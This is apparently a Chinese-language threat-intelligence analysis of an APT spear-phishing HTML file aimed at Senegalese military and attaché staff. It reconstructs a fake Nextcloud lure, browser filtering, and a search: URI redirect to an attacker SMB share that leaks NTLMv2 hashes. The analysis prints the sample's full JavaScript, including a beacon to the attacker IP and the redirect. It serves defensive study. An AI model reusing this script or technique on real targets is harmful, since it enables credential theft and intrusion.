# [sample] APT_SearchURI_SenegalMil_0336851d（2026-10-04 军政武官 Nextcloud 诱饵 HTML 滥用 search 协议重定向公网 SMB）

* **攻击类型**：APT 定向鱼叉式网络钓鱼与跨协议走私攻击（高仿 Nextcloud 共享文档 HTML 诱饵 + 客户端 `User-Agent` 环境分流过滤 + 动态注入 `<meta http-equiv="refresh">` 滥用 Windows `search:` URI 协议重定向公网 SMB 共享窃取 NTLMv2 认证凭据与诱导打开远程目录）
* **活跃时间与地区**：2026-10-04（MalwareBazaar 捕获） · 塞内加尔武装部队及军备武官相关目标（页面内嵌塞内加尔军队总参谋部 `Etat major général des Armées, Camp Dial Diop` 等达喀尔军事机构通信录） · 单样本大小 `35,214` 字节
* **涉事软件与样本**：
  * **恶意家族与投递载体**：`APT-SearchURISMB` / 离线 HTML 鱼叉附件（原始样本名：`Contact Information Regarding Cooperation Armaments and Military Attache Matters.html`，页面 `<title>`：`Contact Information Regarding Cooperation, Armaments and Military Attache Matters`）
  * **跟踪信标与公网 SMB C2 基础设施**：跟踪信标 URL `hxxp://152[.]239[.]119[.]35/thyrs/jgalqwgipoqbg[.]php?id=3dc2181cd70f6105f470ed4f3b968fb75e8681723ee8e9beb908956625ce690d`；公网 SMB 共享路径 `\\152[.]239[.]119[.]35\time\3dc2181cd70f6105f470ed4f3b968fb75e8681723ee8e9beb908956625ce690d`（伪装共享目录显示名 `sharedDocument`）
  * **实样 SHA-256 与本地样本总库路径**：`0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278`（本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/APT-SearchURISMB_0336851d9294_0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/APT-SearchURISMB_0336851d92948169.html`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：军政主题 HTML 投递与单目标唯一信标上报

* **行为序列与强迫交互**：
  1. 攻击者面向塞内加尔武装部队及外交军备武官人员投递名为 `Contact Information Regarding Cooperation Armaments and Military Attache Matters.html` 的定向鱼叉 HTML 附件（35,214 字节）。
  2. 受害者在本地浏览器打开该 HTML 文件后，页面脚本第一时间调用 `fetch(...)` 向公网服务端 `hxxp://152[.]239[.]119[.]35/thyrs/jgalqwgipoqbg[.]php` 发起 HTTP 请求，并附带 64 位十六进制目标专属标识符 `id=3dc2181cd70f6105f470ed4f3b968fb75e8681723ee8e9beb908956625ce690d`，用于精确追踪特定收件人的邮件打开与环境触发情况。
* **真实诱骗原话 / 界面文案**：

> **【HTML 文档标题（英文原文与中文直译）】**
> * `"Contact Information Regarding Cooperation, Armaments and Military Attache Matters"`（关于合作、军备与武官事务的联系信息）

#### 阶段 2：客户端浏览器指纹过滤与强制切换 Chrome / Edge 胁迫

* **行为序列与强迫交互**：
  1. 发送信标后，页面 JavaScript 读取 `navigator.userAgent`，通过正则表达式检测访客环境是否属于移动端（`Mobi|Android|iPhone|iPad|iPod`）、macOS（`Macintosh|Mac OS X`）或 Firefox 浏览器（`Firefox`）。
  2. 若命中上述任一非目标环境，脚本保持正文通信录 `#message` 隐藏，并将高仿 Nextcloud 蓝白视觉风格的提示卡片 `#alertBox` 设为可见（`display: block`），附带 Nextcloud 矢量徽标与实时回显的 `User-Agent` 字符串，明确声称该共享文档仅支持通过 Chrome 或 Microsoft Edge 打开，从而诱导或迫使受害者更换至支持触发 Windows `search:` 外部协议的 Windows Chrome/Edge 环境重新打开附件。
* **真实诱骗原话 / 界面文案**：

> **【高仿 Nextcloud 浏览器环境限制提示框（`#alertBox` 英文原文与中文直译）】**
> * `"Shared document"`（共享文档）
> * `"You are about to use a browser."`（您即将使用浏览器。）
> * `"Access is only available from a web browser Chrome or Microsoft Edge"`（仅可通过 Chrome 或 Microsoft Edge 网页浏览器访问）
> * `"Nextcloud - a safe home for all your data"`（Nextcloud —— 您所有数据的安全家园）

#### 阶段 3：动态注入 `<meta refresh>` 调用 `search:` 协议强制拉起 SMB 共享

* **行为序列与强迫交互**：
  1. 当页面运行于未受限制的 Windows Chrome 或 Microsoft Edge 环境时，脚本绕过 `#alertBox`（保持 `display: none`），在 `<head>` 中动态创建并插入 `<meta http-equiv="refresh">` 元标签。
  2. 该标签将跳转目标设为 `search:query=sharedDocument&crumb=location:\\152[.]239[.]119[.]35\time\3dc2181cd70f6105f470ed4f3b968fb75e8681723ee8e9beb908956625ce690d&displayname=sharedDocument`，且重定向延迟设为 `0` 秒，借浏览器外部协议调用机制强制拉起 Windows 文件资源管理器（Explorer）直接检索并连接攻击者控制的公网 SMB 共享目录。
  3. 注意到 SMB 路径末尾同样拼接了与阶段 1 信标完全一致的 64 位唯一 ID，使服务端能够将特定目标的 SMB 握手与浏览器访问一一关联。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段浏览器系统弹窗以外的施害方附加文字（由 Windows 文件资源管理器以伪造文件夹名 `sharedDocument` 直接呈现远程共享内容）。

#### 阶段 4：NTLMv2 认证静默泄露与 20 秒延迟军政通信录掩护

* **行为序列与强迫交互**：
  1. Windows 资源管理器响应 `search:` 协议连接公网 SMB 共享 `\\152[.]239[.]119[.]35\time\<id>` 时，默认自动向攻击者服务器发起 SMB 协商与 NTLMv2 认证握手，导致受害主机登录用户的 NTLMv2 身份凭据哈希面临静默外泄风险；同时攻击者可在该远程共享目录中放置伪装成文档的 `.lnk` 或恶意载荷，借系统原生文件管理器窗口的信任度诱导受害者进一步双击执行。
  2. 为降低用户因页面长时间空白或系统弹窗而产生的疑虑，脚本预先设定 `setTimeout(..., 20000)`，在协议重定向触发 **20 秒后**自动将隐藏的 `#message` 区块显示出来，呈递一份包含塞内加尔军队总参谋部、国家宪兵队、国防情报与公共关系局（DIRPA）、军校、军队卫生局及军队社会保障机构等 16 个军政单位真实法语联系表的 HTML 表格作为视觉掩护。
* **真实诱骗原话 / 界面文案**：

> **【20 秒延迟后展示的塞内加尔军政通信录表格表头与节选内容（`#message` 法文原文与中文直译）】**
> * 表头：`"Organisme / Adresse / Téléphone / Email"`（机构 / 地址 / 电话 / 邮箱）
> * 机构首行：`"Etat major général des Armées"` / `"Camp Dial Diop Avenue des Jambaars - BP 4042 – Dakar"`（塞内加尔军队总参谋部 / 达喀尔吉阿勒·迪奥普营区）
> * 关联机关：`"Haut commandement de la Gendarmerie nationale"`（国家宪兵最高司令部）、`"Direction de l’Information et des Relations publiques des Armées (DIRPA)"`（军队新闻与公共关系局）、`"Direction de la Protection et de la Sécurité des Armées (DPSA)"`（军队保护与安全局）等。

---

### 真实样本静态逆向与代码对抗特征

1. **客户端信标上报、UA 环境筛选与动态 `search:` 协议注入核心脚本（提取自本地实样 `0336851d...html` 第 254–278 行）**：
   ```javascript
   fetch('hxxp://152[.]239[.]119[.]35/thyrs/jgalqwgipoqbg[.]php?id=3dc2181cd70f6105f470ed4f3b968fb75e8681723ee8e9beb908956625ce690d');
   const ua = navigator.userAgent;

   const isMobile = /Mobi|Android|iPhone|iPad|iPod/i.test(ua);
   const isMac = /Macintosh|Mac OS X/i.test(ua);
   const isFirefox = /Firefox/i.test(ua);

   const alertBox = document.getElementById('alertBox');
   const message = document.getElementById('message');

   if (isMobile || isMac || isFirefox) {
       alertBox.style.display = 'block';
       message.style.display = 'none';
   } else {
       const meta = document.createElement("meta");
       meta.httpEquiv = "refresh";
       meta.content = "0; url=search:query=sharedDocument&crumb=location:\\\\152[.]239[.]119[.]35\\time\\3dc2181cd70f6105f470ed4f3b968fb75e8681723ee8e9beb908956625ce690d&displayname=sharedDocument";
       document.head.appendChild(meta);
       alertBox.style.display = 'none';
       setTimeout(() => {
           message.style.display = 'block';
       }, 20000);
   }
   ```
2. **结构与伪装特征**：
   * 样本内嵌 `data:image/png;base64,...` 编码的 Nextcloud 图标，无外链图片依赖，单文件离线即可呈现完整高仿品牌界面。
   * 未将 `<meta http-equiv="refresh">` 硬编码在 HTML 静态 `<head>` 内，而是结合 `navigator.userAgent` 在运行时通过 `document.createElement("meta")` 动态插入 DOM，配合 `20000 ms` 延迟回退真表格展示，兼顾规避静态 HTML 重定向特征检测与提升目标人工排查时的迷惑性。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无专门公开网页报告（本篇为基于在野样本的独立静态逆向分析档案；关联事件综述：[外交与军政主题 HTML 滥用 search 协议重定向远程 SMB 共享窃密与诱点执行链](./%5BAPT%5D%20%E5%A4%96%E4%BA%A4%E4%B8%8E%E5%86%9B%E6%94%BF%E4%B8%BB%E9%A2%98HTML%E6%BB%A5%E7%94%A8search%E5%8D%8F%E8%AE%AE%E9%87%8D%E5%AE%9A%E5%90%91%E8%BF%9C%E7%A8%8BSMB%E5%85%B1%E4%BA%AB%E7%AA%83%E5%AF%86%E4%B8%8E%E8%AF%B1%E7%82%B9%E6%89%A7%E8%A1%8C%E9%93%BE.md)）
* **真实下载样本**（来源池：MalwareBazaar）：
  * `APT-SearchURISMB` | SHA-256: `0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/APT-SearchURISMB_0336851d9294_0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/APT-SearchURISMB_0336851d92948169.html`
